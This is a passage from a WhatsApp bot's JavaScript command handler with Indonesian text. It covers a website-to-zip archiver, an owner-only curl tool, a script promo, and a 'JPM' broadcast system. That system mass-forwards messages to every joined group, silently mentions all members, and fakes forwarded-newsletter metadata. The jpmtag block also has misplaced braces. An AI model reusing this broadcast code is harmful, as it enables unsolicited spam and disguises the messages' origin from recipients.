          return reply(sock, jid, `> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴜʀʟ ᴡᴇʙꜱɪᴛᴇ.\n> ⬡ ᴄᴏɴᴛᴏʜ : \`${prefix}webtozip https://example.com\``, msg)
        }

        const _wtzParts = _wtzInput.split(/\s+/)
        const _urlWtz = _wtzParts.shift()
        const _optsWtz = {}
        for (const _flagWtz of _wtzParts) {
          const _matchWtz = _flagWtz.match(/^--(depth|pages|files|mb|concurrency)=(\d+)$/i)
          if (!_matchWtz) continue
          const _keyWtz = _matchWtz[1].toLowerCase()
          const _valueWtz = Number(_matchWtz[2])
          if (_keyWtz === 'depth') _optsWtz.maxDepth = _valueWtz
          if (_keyWtz === 'pages') _optsWtz.maxPages = _valueWtz
          if (_keyWtz === 'files') _optsWtz.maxFiles = _valueWtz
          if (_keyWtz === 'mb') _optsWtz.maxTotalBytes = _valueWtz * 1024 * 1024
          if (_keyWtz === 'concurrency') _optsWtz.concurrency = _valueWtz
        }

        await reactLoading()
        let _resultWtz = null
        try {
          await reply(sock, jid, `> ⬣ ᴍᴇɴɢᴀᴍʙɪʟ ʜᴀʟᴀᴍᴀɴ, ᴀꜱᴇᴛ, ᴄꜱꜱ, ᴊꜱ, ᴍᴇᴅɪᴀ ᴅᴀɴ ʟɪɴᴋ ɪɴᴛᴇʀɴᴀʟ...`, msg)
          _resultWtz = await archiveWebsiteToZip(_urlWtz, _optsWtz)
          const _kbWtz = Math.max(1, Math.round(_resultWtz.zipBytes / 1024))
          const _mbWtz = (_resultWtz.stats.bytes / 1024 / 1024).toFixed(2)
          const _captionWtz = [
            `> ⬣ ᴡᴇʙᴛᴏᴢɪᴘ ꜱᴇʟᴇꜱᴀɪ.`,
            `> ⬡ ʜᴀʟᴀᴍᴀɴ : \`${_resultWtz.stats.pages}\``,
            `> ⬡ ꜰɪʟᴇ : \`${_resultWtz.stats.files}\``,
            `> ⬡ ᴅᴀᴛᴀ : \`${_mbWtz} MB\``,
            `> ⬡ ᴢɪᴘ : \`${_kbWtz} KB\``,
            `> ⬡ ɢᴀɢᴀʟ : \`${_resultWtz.stats.failed}\``,
            `> ⬡ ᴇɴᴛʀʏ : \`${_resultWtz.entryFile}\``
          ].join('\n')

          await sock.sendMessage(jid, {
            document: { url: _resultWtz.zipPath },
            fileName: _resultWtz.fileName,
            mimetype: 'application/zip',
            caption: _captionWtz
          }, { quoted: msg })
          await reactDone()
        } catch (err) {
          await reply(sock, jid, `> ⬣ ᴡᴇʙᴛᴏᴢɪᴘ ɢᴀɢᴀʟ.\n> ⬡ ${err?.message || String(err)}`, msg)
        } finally {
          if (_resultWtz?.cleanup) await _resultWtz.cleanup().catch(() => {})
        }
        break
      }

      // ── CURL: test HTTP request langsung dari server ──

      //---------------------[ CURL ] -----------------------\\

      case 'curl': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const _curlInput = text?.trim()
        if (!_curlInput) return reply(sock, jid, `> ⬣ ᴄᴀʀᴀ:\n> \`${prefix}curl https://api.example.com\`\n> \`${prefix}curl POST https://api.example.com {"key":"val"}\`\n> \`${prefix}curl GET https://api.example.com -H Authorization:Bearer xxx\``, msg)
        await reactLoading()
        try {
          const { default: _axiosCurl } = await import('axios')
          // Parse: [METHOD] URL [BODY] [-H Header:Value ...]
          const _curlParts = _curlInput.split(' ')
          let _curlMethod = 'GET', _curlUrl = '', _curlBody = null, _curlHeaders = {}
          const _methods = ['GET','POST','PUT','PATCH','DELETE','HEAD','OPTIONS']
          if (_methods.includes(_curlParts[0]?.toUpperCase())) {
            _curlMethod = _curlParts.shift().toUpperCase()
          }
          _curlUrl = _curlParts.shift() || ''
          // parse -H header flags
          const _restCurl = _curlParts.join(' ')
          const _hMatches = [..._restCurl.matchAll(/-H\s+([^-]+)/g)]
          for (const _hm of _hMatches) {
            const _hParts = _hm[1].trim().split(':')
            if (_hParts.length >= 2) _curlHeaders[_hParts[0].trim()] = _hParts.slice(1).join(':').trim()
          }
          const _bodyStr = _restCurl.replace(/-H\s+[^-]+/g, '').trim()
          if (_bodyStr) {
            try { _curlBody = JSON.parse(_bodyStr) } catch { _curlBody = _bodyStr }
          }
          const _t0 = Date.now()
          const _curlRes = await _axiosCurl({
            method: _curlMethod,
            url: _curlUrl,
            data: _curlBody,
            headers: { 'User-Agent': 'ElynnBot/1.0', ..._curlHeaders },
            timeout: 15000,
            validateStatus: () => true
          })
          const _elapsed = Date.now() - _t0
          const _status = _curlRes.status
          const _resData = typeof _curlRes.data === 'object' ? JSON.stringify(_curlRes.data, null, 2) : String(_curlRes.data)
          const _resStr = _resData.length > 1800 ? _resData.slice(0, 1800) + '\n... (terpotong)' : _resData
          const _statusEmoji = _status < 300 ? '✅' : _status < 400 ? '⚠️' : '❌'
          await reply(sock, jid, `> 乂 *ᴄᴜʀʟ*\n\n╭─[ 📡 *ʀᴇǫᴜᴇꜱᴛ* ]\n│ ⬡ ᴍᴇᴛʜᴏᴅ : \`${_curlMethod}\`\n│ ⬡ ᴜʀʟ : \`${_curlUrl}\`\n│ ⬡ ꜱᴛᴀᴛᴜꜱ : ${_statusEmoji} \`${_status}\`\n│ ⬡ ᴡᴀᴋᴛᴜ : \`${_elapsed} ms\`\n╰─⬣\n\n\`\`\`json\n${_resStr}\n\`\`\``, msg)
          await reactDone()
        } catch (err) {
          await reply(sock, jid, `> ⬣ *ᴇʀʀᴏʀ*\n\`\`\`\n${err.message}\n\`\`\``, msg)
        }
        break
      }

      //---------------------[ BUYSCRIPT / SCRIPT ] -----------------------\\

      case 'buyscript':
      case 'script': {
        await reactLoading()

        const _ownerNum = config.ownerNumber[0]
        const _botLogo = 'https://i.ibb.co/VYzrwy54/elynn00013623.png'
        const _banner1 = 'https://files.catbox.moe/oaal28.png'
        const _banner2 = 'https://files.catbox.moe/me9bqp.png'

        const rich = new AIRich(sock)

        rich.setTitle('乂 𝗦𝗖𝗥𝗜𝗣𝗧 𝗦𝗧𝗢𝗥𝗘')
        rich.setFooter(`✦ ${config.botName} — ꜱᴄʀɪᴘᴛ & ʙᴏᴛ ꜱᴇʀᴠɪᴄᴇ`)

        rich.addText(
          `> 乂 *ꜱᴄʀɪᴘᴛ ꜱᴛᴏʀᴇ*\n` +
          `> ⬡ ꜱᴇᴍᴜᴀ ꜱᴄʀɪᴘᴛ *ɢʀᴀᴛɪꜱ* — ᴊɪᴋᴀ ᴍɪɴᴀᴛ ʜᴜʙᴜɴɢɪ ᴏᴡɴᴇʀ`
        )

        rich.addProduct({
          title: '𝗪𝗔 𝗕𝗼𝘁 𝗕𝘂𝗴𝗯𝘆𝗹𝘆𝗻',
          brand: `${config.botName} • by Elynn`,
          price: 'Gratis',
          sale_price: 'FREE',
          image_url: _botLogo,
          icon_url: _botLogo,
        })

        rich.addText(
          `╭─[ ⬡ *ꜰɪᴛᴜʀ ʙᴏᴛ* ]\n` +
          `│ ⬡ ʙᴀꜱᴇ    : \`elynn-baileys\`\n` +
          `│ ⬡ ꜰɪᴛᴜʀ   : \`ᴀɪ, ʀᴘɢ, ᴅᴏᴡɴʟᴏᴀᴅ, ᴛᴏᴏʟꜱ\`\n` +
          `│ ⬡ ᴘʟᴜɢɪɴ  : \`ꜱᴜᴘᴘᴏʀᴛ ᴅʏɴᴀᴍɪᴄ\`\n` +
          `│ ⬡ ꜱᴛᴀᴛᴜꜱ  : \`FREE ✅\`\n` +
          `╰─⬣`
        )

        rich.addProduct([
          {
            title: '𝗕𝗮𝗻𝗻𝗲𝗿 𝗦𝘁𝗼𝗿𝗲 ①',
            brand: 'Elynn Store • FREE',
            price: 'Gratis',
            sale_price: 'FREE',
            image_url: _banner1,
            icon_url: _botLogo,
          },
          {
            title: '𝗕𝗮𝗻𝗻𝗲𝗿 𝗦𝘁𝗼𝗿𝗲 ②',
            brand: 'Elynn Store • FREE',
            price: 'Gratis',
            sale_price: 'FREE',
            image_url: _banner2,
            icon_url: _botLogo,
          },
        ])

        rich.addText(
          `╭─[ ⬡ *ɪɴꜰᴏ* ]\n` +
          `│ ⬡ ꜱᴄʀɪᴘᴛ ɪɴɪ *ɢʀᴀᴛɪꜱ*\n` +
          `│ ⬡ ᴊɪᴋᴀ ᴍɪɴᴀᴛ ʜᴜʙᴜɴɢɪ ᴏᴡɴᴇʀ\n` +
          `│ ⬡ ɴᴏ  : \`+${_ownerNum}\`\n` +
          `╰─⬣`
        )

        rich.addSuggest([
          `${prefix}owner`,
          `${prefix}menu`,
        ])

        await rich.send(jid, {
          quoted: fakeEventCombo,
          forwarded: true,
        })

        await reactDone()
        break
      }

      // ════════════════════════════════════════════════════════════════════
      // ██  JPM SYSTEM — Just Private Message / Broadcast System          ██
      // ════════════════════════════════════════════════════════════════════

      //---------------------[ JPMMENU ] -----------------------\\

      case 'jpmmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listJpm}`)
        break

      // ── jpm: broadcast text/media ke semua grup + private ──

      //---------------------[ JPM ] -----------------------\\

      case 'jpm': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        if (globalThis._jpmRunning) return reply(sock, jid, '> ⬣ ᴊᴘᴍ ꜱᴇᴅᴀɴɢ ʙᴇʀᴊᴀʟᴀɴ! ᴋᴇᴛɪᴋ `' + prefix + 'ᴊᴇᴅᴀᴊᴘᴍ` ᴜɴᴛᴜᴋ ʜᴇɴᴛɪᴋᴀɴ.', msg)

        // Cek ada isi text/media
        const jpmQuotedMsg = Object.values(msg.message || {}).map(v => v?.contextInfo).find(c => c?.quotedMessage)?.quotedMessage || null
        const jpmText = text?.trim() || null

        if (!jpmText && !jpmQuotedMsg) {
          const jpmHintBtn = new Button(sock)
          jpmHintBtn.setTitle('📣 𝗝𝗣𝗠 — 𝗕𝗥𝗢𝗔𝗗𝗖𝗔𝗦𝗧')
          jpmHintBtn.setBody(
            `*📣 ᴄᴀʀᴀ ᴘᴀᴋᴀɪ ᴊᴘᴍ*\n\n` +
            `*ᴋɪʀɪᴍ ᴛᴇxᴛ:*\n\`${prefix}jpm <pesan>\`\n\n` +
            `*ʀᴇᴘʟʏ ᴘᴇꜱᴀɴ:*\nʀᴇᴘʟʏ ᴘᴇꜱᴀɴ ʟᴀʟᴜ ᴋᴇᴛɪᴋ \`${prefix}jpm\`\n\n` +
            `*🎯 ᴛᴀʀɢᴇᴛ:* ꜱᴇᴍᴜᴀ ɢʀᴜᴘ & ᴘʀɪᴠᴀᴛᴇ ᴄʜᴀᴛ\n` +
            `*⏱️ ᴅᴇʟᴀʏ ꜱᴀᴀᴛ ɪɴɪ:* \`${globalThis._jpmDelay || 2000}ms\`\n` +
            `*🛑 ꜱᴛᴏᴘ:* \`${prefix}jedajpm\``
          )
          jpmHintBtn.setFooter('✦ ᴇʟʏɴɴ ʙʀᴏᴀᴅᴄᴀꜱᴛ')
          jpmHintBtn.addReply('📂 𝗟𝗶𝗵𝗮𝘁 𝗚𝗿𝘂𝗽', `${prefix}listgc`)
          jpmHintBtn.addReply('⏱️ 𝗔𝘁𝘂𝗿 𝗗𝗲𝗹𝗮𝘆', `${prefix}setdelayjpm`)
          await jpmHintBtn.send(jid, { quoted: msg })
          break
        }

        const jpmDelay = globalThis._jpmDelay || 2000
        const jpmBlacklist = globalThis._jpmBlacklist || []

        // Ambil semua chats
        let allTargets = []
        try {
          const chats = await sock.groupFetchAllParticipating()
          for (const [gcJid] of Object.entries(chats)) {
            if (!jpmBlacklist.includes(gcJid)) allTargets.push({ jid: gcJid, type: 'group' })
          }
        } catch {}

        // Simpan state buat resume
        globalThis._jpmPausedTargets = allTargets
        globalThis._jpmPausedText    = jpmText
        globalThis._jpmPausedQuoted  = jpmQuotedMsg
        globalThis._jpmPausedType    = 'jpm'
        globalThis._jpmPausedSent    = 0
        globalThis._jpmPausedTotal   = allTargets.length
        globalThis._jpmRunning = true

        const progMsg = await sock.sendMessage(jid, {
          text: `\`[📡] ꜱᴛᴀʀᴛ ᴊᴘᴍ — ${allTargets.length} ᴛᴀʀɢᴇᴛ | ᴅᴇʟᴀʏ: ${jpmDelay}ms\``
        }, { quoted: msg })

        let sent = 0, failed = 0
        for (let _i = 0; _i < allTargets.length; _i++) {
          const target = allTargets[_i]
          if (!globalThis._jpmRunning) {
            // Simpan sisa target buat resume
            globalThis._jpmPausedTargets = allTargets.slice(_i)
            globalThis._jpmPausedSent    = sent
            break
          }
          try {
            if (jpmQuotedMsg) {
              const msgType = Object.keys(jpmQuotedMsg).find(k => k !== 'messageContextInfo')
              if (msgType) {
                await sock.sendMessage(target.jid, { forward: { key: { remoteJid: jid, id: 'quoted' }, message: jpmQuotedMsg } })
              }
            } else {
              await sock.sendMessage(target.jid, { text: jpmText, contextInfo: { isForwarded: true, forwardingScore: 999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } } })
            }
            sent++
          } catch { failed++ }

          if (sent % 5 === 0) {
            await sock.sendMessage(jid, {
              text: `\`[📡] ᴊᴘᴍ: ${sent}/${allTargets.length} ᴛᴇʀᴋɪʀɪᴍ | ❌ ${failed} ɢᴀɢᴀʟ\``,
              edit: progMsg.key
            })
          }
          await new Promise(r => setTimeout(r, jpmDelay))
        }

        globalThis._jpmRunning = false
        if (globalThis._jpmPausedTargets?.length > 0 && sent < allTargets.length) {
          // Dihentikan di tengah
          await sock.sendMessage(jid, {
            text: `\`[⏸️] ᴊᴘᴍ ᴅɪᴊᴇᴅᴀ — ${sent} ᴛᴇʀᴋɪʀɪᴍ | ꜱɪꜱᴀ: ${allTargets.length - sent} | ᴋᴇᴛɪᴋ ${prefix}resumejpm ᴜɴᴛᴜᴋ ʟᴀɴᴊᴜᴛ\``,
            edit: progMsg.key
          })
        } else {
          globalThis._jpmPausedTargets = []
          await sock.sendMessage(jid, {
            text: `\`[✅] ᴊᴘᴍ ꜱᴇʟᴇꜱᴀɪ — ${sent} ᴛᴇʀᴋɪʀɪᴍ | ❌ ${failed} ɢᴀɢᴀʟ\``,
            edit: progMsg.key
          })
        }
        await reactDone()
        break
      }

      // ── jpmtag: hidetag broadcast ke semua grup ──

      //---------------------[ JPMTAG ] -----------------------\\

      case 'jpmtag': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        if (globalThis._jpmRunning) return reply(sock, jid, '> ⬣ ᴊᴘᴍ ꜱᴇᴅᴀɴɢ ʙᴇʀᴊᴀʟᴀɴ! ᴋᴇᴛɪᴋ `' + prefix + 'ᴊᴇᴅᴀᴊᴘᴍ` ᴜɴᴛᴜᴋ ʜᴇɴᴛɪᴋᴀɴ.', msg)

        const jpmtagText = text?.trim() || '\u200b'
        const jpmtagDelay = globalThis._jpmDelay || 2000
        const jpmtagBL = globalThis._jpmBlacklist || []

        let jpmtagGroups = []
        try {
          const chats = await sock.groupFetchAllParticipating()
          for (const [gcJid, meta] of Object.entries(chats)) {
            if (!jpmtagBL.includes(gcJid)) jpmtagGroups.push({ jid: gcJid, participants: meta.participants.map(p => p.id) })
          }
        } catch { return reply(sock, jid, '> ❌ ɢᴀɢᴀʟ ᴀᴍʙɪʟ ᴅᴀᴛᴀ ɢʀᴜᴘ.', msg) }

        globalThis._jpmPausedTargets = jpmtagGroups
        globalThis._jpmPausedText    = jpmtagText
        globalThis._jpmPausedQuoted  = null
        globalThis._jpmPausedType    = 'jpmtag'
        globalThis._jpmPausedSent    = 0
        globalThis._jpmPausedTotal   = jpmtagGroups.length
        globalThis._jpmRunning = true

        const tagProgMsg = await sock.sendMessage(jid, {
          text: `\`[📡] ᴊᴘᴍᴛᴀɢ ꜱᴛᴀʀᴛ — ${jpmtagGroups.length} ɢʀᴜᴘ\``
        }, { quoted: msg })

        let tagSent = 0, tagFailed = 0
        for (let _ti = 0; _ti < jpmtagGroups.length; _ti++) {
          const g = jpmtagGroups[_ti]
          if (!globalThis._jpmRunning) {
            globalThis._jpmPausedTargets = jpmtagGroups.slice(_ti)
            globalThis._jpmPausedSent    = tagSent
            break
          }
          try {
            await sock.sendMessage(g.jid, {
              text: jpmtagText,
              mentions: g.participants,
              contextInfo: { isForwarded: true, forwardingScore: 1, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } }
            })
            tagSent++
          } catch { tagFailed++ }

          if (tagSent % 5 === 0) {
            await sock.sendMessage(jid, { text: `\`[📡] ᴊᴘᴍᴛᴀɢ: ${tagSent}/${jpmtagGroups.length} ɢʀᴜᴘ\``, edit: tagProgMsg.key })
          }
          await new Promise(r => setTimeout(r, jpmtagDelay))
        }

        globalThis._jpmRunning = false
        if (globalThis._jpmPausedTargets?.length > 0 && tagSent < jpmtagGroups.length) {
          await sock.sendMessage(jid, {
            text: `\`[⏸️] ᴊᴘᴍᴛᴀɢ ᴅɪᴊᴇᴅᴀ — ${tagSent} ᴛᴇʀᴋɪʀɪᴍ | ꜱɪꜱᴀ: ${jpmtagGroups.length - tagSent} | ᴋᴇᴛɪᴋ ${prefix}resumejpm ᴜɴᴛᴜᴋ ʟᴀɴᴊᴜᴛ\``,
            edit: tagProgMsg.key
          })
        } else {
          globalThis._jpmPausedTargets = []
          await sock.sendMessage(jid, {
            text: `\`[✅] ᴊᴘᴍᴛᴀɢ ꜱᴇʟᴇꜱᴀɪ — ${tagSent} ʙᴇʀʜᴀꜱɪʟ | ❌ ${tagFailed} ɢᴀɢᴀʟ\``,
            edit: tagProgMsg.key
        })
        await reactDone()
        break
        }
      }

      // ── jpmch: broadcast ke channel ──

      //---------------------[ JPMCH ] -----------------------\\

      case 'jpmch': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        if (globalThis._jpmRunning) return reply(sock, jid, '> ⬣ ᴊᴘᴍ ꜱᴇᴅᴀɴɢ ʙᴇʀᴊᴀʟᴀɴ!', msg)

        const jpmchText = text?.trim() || null
        const jpmchQuoted = Object.values(msg.message || {}).map(v => v?.contextInfo).find(c => c?.quotedMessage)?.quotedMessage || null

        // Ambil channel pertama yang difollow akun bot (data asli dari WA)
        let realChannelId = config.channelId
        let realChannelName = config.channelName
        try {
          const subscribed = await sock.newsletterSubscribed()
          const newsletters = Array.isArray(subscribed) ? subscribed : (subscribed?.newsletters || subscribed?.result || [])
          if (newsletters.length > 0) {
            const first = newsletters[0]
            realChannelId = first.id || first.thread_metadata?.id || config.channelId
            realChannelName = first.name || first.thread_metadata?.name?.text || config.channelName
          }
        } catch {}

        if (!jpmchText && !jpmchQuoted) {
          const jpmchHint = new Button(sock)
          jpmchHint.setTitle('📺 𝗝𝗣𝗠 𝗖𝗛𝗔𝗡𝗡𝗘𝗟')
          jpmchHint.setBody(
            `*📺 ᴄᴀʀᴀ ᴊᴘᴍ ᴄʜᴀɴɴᴇʟ*\n\n` +
            `*ᴋɪʀɪᴍ ᴛᴇxᴛ:*\n\`${prefix}jpmch <pesan>\`\n\n` +
            `*ʀᴇᴘʟʏ ᴘᴇꜱᴀɴ:*\nʀᴇᴘʟʏ ᴘᴇꜱᴀɴ ʟᴀʟᴜ \`${prefix}jpmch\`\n\n` +
            `*🎯 ᴄʜᴀɴɴᴇʟ ᴛᴀʀɢᴇᴛ:* ${realChannelName}`
          )
          jpmchHint.setFooter('✦ ᴇʟʏɴɴ ᴄʜᴀɴɴᴇʟ')
          jpmchHint.addReply('📡 𝗟𝗶𝗵𝗮𝘁 𝗖𝗵𝗮𝗻𝗻𝗲𝗹', `${prefix}listchannel`)
          jpmchHint.addUrl('📺 𝗕𝘂𝗸𝗮 𝗖𝗵𝗮𝗻𝗻𝗲𝗹', `https://whatsapp.com/channel/${realChannelId.split('@')[0]}`)
          await jpmchHint.send(jid, { quoted: msg })
          break
        }

        globalThis._jpmRunning = true
        const chProgMsg = await sock.sendMessage(jid, { text: `\`[📺] ᴊᴘᴍᴄʜ ꜱᴇᴅᴀɴɢ ᴅɪᴋɪʀɪᴍ...\`` }, { quoted: msg })

        try {
          if (jpmchQuoted) {
            const chMsgType = Object.keys(jpmchQuoted).find(k => k !== 'messageContextInfo')
            if (chMsgType) {
              await sock.sendMessage(realChannelId, { forward: { key: { remoteJid: jid, id: 'quoted' }, message: jpmchQuoted } })
            }
          } else {
            await sock.sendMessage(realChannelId, { text: jpmchText })
          }
          await sock.sendMessage(jid, { text: `\`[✅] ᴊᴘᴍᴄʜ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴋɪʀɪᴍ ᴋᴇ ${realChannelName}!\``, edit: chProgMsg.key })
        } catch (e) {
          await sock.sendMessage(jid, { text: `\`[❌] ɢᴀɢᴀʟ: ${e.message}\``, edit: chProgMsg.key })
        }

        globalThis._jpmRunning = false
        await reactDone()
        break
      }

      // ── jpmbl: blacklist grup dari JPM ──

      //---------------------[ JPMBL ] -----------------------\\

      case 'jpmbl': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        if (!globalThis._jpmBlacklist) globalThis._jpmBlacklist = []

        const blTarget = text?.trim() || jid
        if (!blTarget.endsWith('@g.us')) {
          return reply(sock, jid, `> ❌ ʜᴀʀᴜꜱ ʟɪɴᴋ ɢʀᴜᴘ ᴀᴛᴀᴜ ᴅɪᴋᴇᴛɪᴋ ᴅɪ ɢʀᴜᴘ ᴛᴇʀꜱᴇʙᴜᴛ.\n> ⬡ ᴄᴏɴᴛᴏʜ: \`${prefix}jpmbl 628xxxx@g.us\`\n> ⬡ ᴀᴛᴀᴜ ᴋᴇᴛɪᴋ \`${prefix}jpmbl\` ᴅɪ ᴅᴀʟᴀᴍ ɢʀᴜᴘ`, msg)
        }
        if (globalThis._jpmBlacklist.includes(blTarget)) {
          return reply(sock, jid, `> ⬣ ɢʀᴜᴘ \`${blTarget}\` ꜱᴜᴅᴀʜ ᴅɪ ʙʟᴀᴄᴋʟɪꜱᴛ.`, msg)
        }

        globalThis._jpmBlacklist.push(blTarget)

        const blBtn = new Button(sock)
        blBtn.setTitle('⛔ 𝗝𝗣𝗠 𝗕𝗟𝗔𝗖𝗞𝗟𝗜𝗦𝗧')
        blBtn.setBody(
          `*⛔ ɢʀᴜᴘ ᴅɪʙʟᴀᴄᴋʟɪꜱᴛ*\n\n` +
          `*ᴊɪᴅ:* \`${blTarget}\`\n` +
          `*ᴛᴏᴛᴀʟ:* ${globalThis._jpmBlacklist.length} ɢʀᴜᴘ ᴅɪʙʟᴏᴋɪʀ`
        )
        blBtn.setFooter('✦ ᴊᴘᴍ ʙʟᴀᴄᴋʟɪꜱᴛ')
        blBtn.addReply('📋 𝗟𝗶𝗵𝗮𝘁 𝗕𝗹𝗮𝗰𝗸𝗹𝗶𝘀𝘁', `${prefix}jpmbllist`)
        blBtn.addReply('🗑️ 𝗛𝗮𝗽𝘂𝘀 𝗱𝗮𝗿𝗶 𝗕𝗟', `${prefix}jpmblrm ${blTarget}`)
        await blBtn.send(jid, { quoted: msg })
        await reactDone()
        break
      }

      // ── jpmbllist: lihat daftar blacklist JPM ──

      //---------------------[ JPMBLLIST ] -----------------------\\

      case 'jpmbllist': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const blList = globalThis._jpmBlacklist || []
        if (blList.length === 0) return reply(sock, jid, '> ⬣ ᴅᴀꜰᴛᴀʀ ʙʟᴀᴄᴋʟɪꜱᴛ ᴋᴏꜱᴏɴɢ.', msg)

        const blBtn2 = new Button(sock)
        blBtn2.setTitle(`📋 𝗝𝗣𝗠 𝗕𝗟𝗔𝗖𝗞𝗟𝗜𝗦𝗧 (${blList.length})`)
        let blBody = `*📋 ᴅᴀꜰᴛᴀʀ ʙʟᴀᴄᴋʟɪꜱᴛ ᴊᴘᴍ*\n\n`
        blList.forEach((b, i) => { blBody += `*${i + 1}.* \`${b}\`\n` })
        blBody += `\n*ᴛᴏᴛᴀʟ:* ${blList.length} ɢʀᴜᴘ`
        blBtn2.setBody(blBody)
        blBtn2.setFooter('✦ ᴊᴘᴍ ꜱʏꜱᴛᴇᴍ')
        blBtn2.addReply('🗑️ 𝗛𝗮𝗽𝘂𝘀 𝗦𝗲𝗺𝘂𝗮 𝗕𝗟', `${prefix}jpmblrm all`)
        await blBtn2.send(jid, { quoted: msg })
        await reactDone()
        break
      }

      // ── jpmblrm: hapus dari blacklist JPM ──

      //---------------------[ JPMBLRM ] -----------------------\\

      case 'jpmblrm': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        if (!globalThis._jpmBlacklist) globalThis._jpmBlacklist = []

        const rmTarget = text?.trim()
        if (!rmTarget) return reply(sock, jid, `> ⬣ ᴄᴏɴᴛᴏʜ: \`${prefix}jpmblrm 628xxx@g.us\` ᴀᴛᴀᴜ \`${prefix}jpmblrm all\``, msg)

        if (rmTarget === 'all') {
          globalThis._jpmBlacklist = []
          return reply(sock, jid, '> ✅ ꜱᴇᴍᴜᴀ ʙʟᴀᴄᴋʟɪꜱᴛ ᴅɪʜᴀᴘᴜꜱ.', msg)
        }

        const beforeLen = globalThis._jpmBlacklist.length
        globalThis._jpmBlacklist = globalThis._jpmBlacklist.filter(b => b !== rmTarget)
        if (globalThis._jpmBlacklist.length === beforeLen) return reply(sock, jid, `> ⬣ \`${rmTarget}\` ᴛɪᴅᴀᴋ ᴀᴅᴀ ᴅɪ ʙʟᴀᴄᴋʟɪꜱᴛ.`, msg)

        reply(sock, jid, `> ✅ \`${rmTarget}\` ᴅɪʜᴀᴘᴜꜱ ᴅᴀʀɪ ʙʟᴀᴄᴋʟɪꜱᴛ.`, msg)
        await reactDone()
        break
      }

      // ── setdelayjpm: atur delay broadcast JPM (dalam ms) ──

      //---------------------[ SETDELAYJPM ] -----------------------\\

      case 'setdelayjpm': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

        const delayVal = parseInt(text?.trim())
        if (isNaN(delayVal) || delayVal < 500) {
          const delayBtn = new Button(sock)
          delayBtn.setTitle('⏱️ 𝗦𝗘𝗧 𝗗𝗘𝗟𝗔𝗬 𝗝𝗣𝗠')
          delayBtn.setBody(
            `*⏱️ ᴀᴛᴜʀ ᴅᴇʟᴀʏ ᴊᴘᴍ*\n\n` +
            `*ᴅᴇʟᴀʏ ꜱᴀᴀᴛ ɪɴɪ:* \`${globalThis._jpmDelay || 2000}ms\`\n\n` +
            `*ᴄᴀʀᴀ:* \`${prefix}setdelayjpm <ms>\`\n` +
            `*ᴄᴏɴᴛᴏʜ:* \`${prefix}setdelayjpm 3000\`\n\n` +
            `⚠️ ᴍɪɴ ᴅᴇʟᴀʏ: 500ᴍꜱ\n` +
            `💡 ʀᴇᴋᴏᴍᴇɴᴅᴀꜱɪ: 2000–5000ᴍꜱ`
          )
          delayBtn.setFooter('✦ ᴊᴘᴍ ᴅᴇʟᴀʏ ꜱᴇᴛᴛɪɴɢ')
          delayBtn.addReply('⚡ 𝟮 𝗗𝗲𝘁𝗶𝗸', `${prefix}setdelayjpm 2000`)
          delayBtn.addReply('🕐 𝟯 𝗗𝗲𝘁𝗶𝗸', `${prefix}setdelayjpm 3000`)
          delayBtn.addReply('🐢 𝟱 𝗗𝗲𝘁𝗶𝗸', `${prefix}setdelayjpm 5000`)
          await delayBtn.send(jid, { quoted: msg })
          break
        }

        globalThis._jpmDelay = delayVal
        const delayDoneBtn = new Button(sock)
        delayDoneBtn.setTitle('✅ 𝗗𝗘𝗟𝗔𝗬 𝗗𝗜𝗦𝗘𝗧')
        delayDoneBtn.setBody(
          `*✅ ᴅᴇʟᴀʏ ᴊᴘᴍ ᴅɪᴘᴇʀʙᴀʀᴜɪ*\n\n` +
          `*ᴅᴇʟᴀʏ ʙᴀʀᴜ:* \`${delayVal}ms\`\n` +
          `*ꜱᴇᴛᴀʀᴀ:* ~${(delayVal / 1000).toFixed(1)} ᴅᴇᴛɪᴋ ᴘᴇʀ ᴘᴇꜱᴀɴ`
        )
        delayDoneBtn.setFooter('✦ ᴊᴘᴍ ꜱʏꜱᴛᴇᴍ')
        delayDoneBtn.addReply('📣 𝗠𝘂𝗹𝗮𝗶 𝗝𝗣𝗠', `${prefix}jpm`)
        await delayDoneBtn.send(jid, { quoted: msg })
        await reactDone()
        break
      }

      // ── jedajpm: hentikan broadcast JPM yang sedang jalan ──

      //---------------------[ JEDAJPM ] -----------------------\\

      case 'jedajpm': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

        // Kalo ga ada jpm aktif
        if (!globalThis._jpmRunning) {
          const noJpmBtn = new Button(sock)
          noJpmBtn.setTitle('⬣ 𝗝𝗣𝗠 𝗧𝗜𝗗𝗔𝗞 𝗔𝗞𝗧𝗜𝗙')
          noJpmBtn.setBody(
            `*⬣ ᴊᴘᴍ ꜱᴛᴀᴛᴜꜱ*\n\n` +
            `ꜱᴀᴀᴛ ɪɴɪ ᴛɪᴅᴀᴋ ᴀᴅᴀ ʙʀᴏᴀᴅᴄᴀꜱᴛ ʏᴀɴɢ ꜱᴇᴅᴀɴɢ ʙᴇʀᴊᴀʟᴀɴ.`
          )
          noJpmBtn.setFooter('✦ ᴊᴘᴍ ꜱʏꜱᴛᴇᴍ')
          noJpmBtn.addReply('📣 𝗠𝘂𝗹𝗮𝗶 𝗝𝗣𝗠', `${prefix}jpm`)
          await noJpmBtn.send(jid, { quoted: msg })
          break
        }

        // Ada jpm aktif — pause dan simpan state
        globalThis._jpmRunning = false

        // Simpan context broadcast yang lagi jalan buat bisa resume
        // State disimpan di _jpmPaused oleh loop jpm/jpmtag/jpmch saat break
        const pausedType = globalThis._jpmPausedType || 'jpm'
        const pausedSent = globalThis._jpmPausedSent || 0
        const pausedTotal = globalThis._jpmPausedTotal || 0
        const pausedResume = globalThis._jpmPausedCmd || `${prefix}jpm`

